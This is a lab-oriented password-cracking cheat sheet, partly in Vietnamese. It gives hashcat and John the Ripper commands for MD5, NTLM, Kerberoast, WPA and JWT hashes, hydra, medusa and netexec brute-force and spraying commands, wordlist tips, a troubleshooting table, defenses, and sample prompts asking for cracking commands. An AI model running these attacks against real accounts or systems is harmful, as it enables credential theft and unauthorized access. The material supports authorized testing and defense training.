# 18 — Password & Hash Cheatsheet (lab / authorized)

## 1. Quick hash identification

```bash
hashid '5f4dcc3b5aa765d61d8327deb882cf99'          # hoặc hash-identifier / python3 hashid.py
echo -n 'password' | md5sum ; echo -n 'password' | sha1sum ; echo -n 'password' | sha256sum
# định dạng hay gặp: bcrypt $2y$/$2b$, sha512crypt $6$, md5crypt $1$, argon2 $argon2id$, phpass $P$, MSSQL 0x0100..., NTLM 32 hex
```

## 2. hashcat — common modes

| Mode | Type | Sample command |
|---|---|---|
| 0 | MD5 | `hashcat -m 0 -a 0 h.txt rockyou.txt -r best64.rule` |
| 100 | SHA1 | `hashcat -m 100 -a 0 h.txt rockyou.txt` |
| 1000 | NTLM | `hashcat -m 1000 -a 0 ntlm.txt rockyou.txt` |
| 13100 | Kerberoast TGS | `hashcat -m 13100 -a 0 kerb.txt rockyou.txt` |
| 18200 | AS-REP roast | `hashcat -m 18200 -a 0 asrep.txt rockyou.txt` |
| 22000 | WPA-PBKDF2-PMKID+EAPOL | `hashcat -m 22000 -a 0 cap.22000 rockyou.txt` |
| 3200 | bcrypt | `hashcat -m 3200 -a 0 bcrypt.txt rockyou.txt` |
| 5400/7400 | sha1crypt/sha256crypt | `hashcat -m 7400 -a 0 h.txt rockyou.txt` |
| 1800 | sha512crypt ($6$) | `hashcat -m 1800 -a 0 shadow.txt rockyou.txt` |
| 5600 | NetNTLMv2 | `hashcat -m 5600 -a 0 netntlmv2.txt rockyou.txt` |
| 13600 | WinZip | `hashcat -m 13600 -a 0 zip.hash rockyou.txt` |
| 11600 | 7-Zip | `hashcat -m 11600 -a 0 7z.hash rockyou.txt` |
| 16500 | JWT (HS256) | `hashcat -m 16500 -a 0 jwt.txt rockyou.txt` |
| 0 + `-a 3` | Mask | `hashcat -m 1000 -a 3 ntlm.txt ?u?l?l?l?l?d?d?s` |

Usage by situation:

```bash
# 1) Wordlist + rule
hashcat -m 13100 -a 0 kerb.txt /usr/share/seclists/Passwords/Leaked-Databases/rockyou.txt \
  -r /usr/share/hashcat/rules/best64.rule -r /usr/share/hashcat/rules/d3ad0ne.rule
# 2) Mask và hybrid
hashcat -m 1000 -a 3 ntlm.txt 'Company?d?d?d?d'                 # Company + 4 số
hashcat -m 1000 -a 6 ntlm.txt rockyou.txt '?d?d'               # dict + 2 số (?d)
# 3) Tấn công theo mốc biết (known plaintext) / positional
hashcat -m 0 -a 0 h.txt words.txt --stdout --increment --increment-min 4 --increment-max 8
# 4) Kernel: -d 1 (GPU0), -D 2; chạy nền: --session=lab --restore
hashcat --session=lab -m 1000 -a 0 ntlm.txt rockyou.txt --status --status-timer=30
```

- Full mode list: `hashcat --example-hashes | less`, or `hashcat -h | grep <từ khoá>`.
- **bkcrack** for legacy ZipCrypto zips with known plaintext: `bkcrack -C file.zip -c known.txt -p plain.txt`; `fcrackzip -u -D -p rockyou.txt file.zip`.
- **John the Ripper**: `john --format=raw-md5 --wordlist=rockyou.txt h.txt`; `john --format=krb5tgs kerb.txt`; `unshadow passwd shadow > u.txt && john u.txt`; `john --show --format=... h.txt`.
- **JWT secret**: `hashcat -m 16500 jwt.txt rockyou.txt` or `flask-unsign --unsign --cookie '<cookie>' --wordlist rockyou.txt`.

## 3. Online — hydra / medusa / ncrack / netexec

```bash
# SSH / FTP / HTTP basic / form POST
hydra -L users.txt -P rockyou.txt ssh://10.10.10.5 -t 4 -V -f
hydra -L users.txt -P rockyou.txt 10.10.10.5 ftp -f
hydra -L users.txt -P rockyou.txt 10.10.10.5 http-post-form '/login:user=^USER^&pass=^PASS^:Invalid credentials' -f -t 4
hydra -l admin -P rockyou.txt 10.10.10.5 http-get /admin/ -s 8080 -f
medusa -h 10.10.10.5 -U users.txt -P rockyou.txt -M ssh -t 4 -f
netexec smb 10.10.10.5 -u users.txt -p rockyou.txt --continue-on-success   # lưu ý lockout
```

- **Always check the lockout policy first** (AD: `net accounts /domain`, `nxc smb <dc> -u user -p pass --pass-pol`); spray 1–2 passwords per hour across many users instead of hammering one user.
- Forms: inspect the Burp request, replace user/pass with `^USER^`/`^PASS^`, pick a fail string that appears only once in the error response, add `H=Cookie: ...` if needed.
- Throttle: `-t 4` (hydra defaults to 16), `-W 3` (wait seconds), skip `-V` when logs get large.

## 4. Wordlists & rules (SecLists)

```bash
# /usr/share/seclists (hoặc git clone https://github.com/danielmiessler/SecLists)
ls /usr/share/seclists/Passwords/Leaked-Databases/ | head
# wordlist theo ngữ cảnh: tên công ty, thành phố, năm, mùa
cewl -d 3 -m 6 -w custom.txt https://target.example
# sinh biến thể: hashcat --stdout rockyou.txt -r best64.rule -r d3ad0ne.rule > mutated.txt
# username: /usr/share/seclists/Usernames/xato-net-10-million-usernames.txt, names.txt (first.last, flast...)
```

- Useful rules: `best64`, `OneRuleToRuleThemAll.rule`, `dive.rule`, `rockyou-30000.rule`.
- Common packs: `rockyou.txt`, `Common-Credentials/10-million-password-list-top-1000000.txt`, `darkweb2017-top10000.txt`, `Passwords/Wifi/`, `Passwords/Common-Credentials/`.
- Smart masks: `?u?l?l?l?d?d?d?d`, `?u?l?l?l?l?d?d?d?s`, year `20?d?d` — combine with `-a 6`/`-a 7` (dict + mask).

## 5. Common error table

| Error | Cause | Fix |
|---|---|---|
| `Token length exception` | wrong mode / malformed hash | check `hashid`, `hashcat --example-hashes -m N` |
| `No hashes loaded` | file has headers/whitespace | extract the right hash column (e.g. `$krb5tgs$...`), strip CRLF |
| `Exhausted` very fast | small wordlist / mask missing positions | add rules, `--increment`, check length |
| `Out of memory` / `CL_OUT_OF_RESOURCES` | weak GPU, big wordlist + many rules | lower `-w 1`, `--kernel-accel`, use `--stdout` pipe |
| Hydra `connection refused` / `0 valid password` | service not up / wrong fail string | `-V -f -t 1` to debug 1 request; verify the fail string |
| Account locked out | spraying too fast, policy not checked | stop, use lockout threshold / 2, wait for the reset window |
| bcrypt slow | high cost factor | accept it, trim wordlist/rules, prefer a strong GPU |

## 6. Defenses

1. Password policy based on length + breached-password screening, no arbitrary expiration.
2. MFA everywhere (prefer WebAuthn/passkey); risk-based rate limits + lockout; CAPTCHA on login forms.
3. Password hashing: Argon2id / bcrypt cost ≥ 12 / scrypt; no raw MD5/SHA1; per-user salt + pepper.
4. AD: ban RC4 (krbtgt AES), disable weak preauth? (no — keep preauth on by default), long password policy, LAPS for local admin, protect ADCS, audit Kerberoast/AS-REP (4768/4769 RC4).
5. Monitoring: many failed logins from the same IP/user (4625), spraying (many users in a short window), `nxc`/hydra signatures; don't expose SSH/FTP publicly.
6. User training: passphrases, password managers; leaked-credential monitoring (HIBP domain monitoring).
7. Protect backup/hash files: keep `shadow`/`SAM`/`NTDS.dit` unreadable; encrypt backups; restrict `secretsdump` paths.

## 7. Sample prompts for GAUGE

```
Mình có file kerb.txt từ lab (Kerberoast) và rockyou.txt.
Viết lệnh hashcat nhận diện mode đúng, chạy best64 + one rule, resume nếu dừng,
kèm lệnh xem tiến độ và thời gian ước tính. Chỉ lệnh.
```

```
Viết script Python kiểm tra hash format (NTLM, $6$, $2y$, $krb5tgs$) từ file,
rồi sinh lệnh hashcat tương ứng mỗi loại, gom kết quả vào cracked.txt.
```
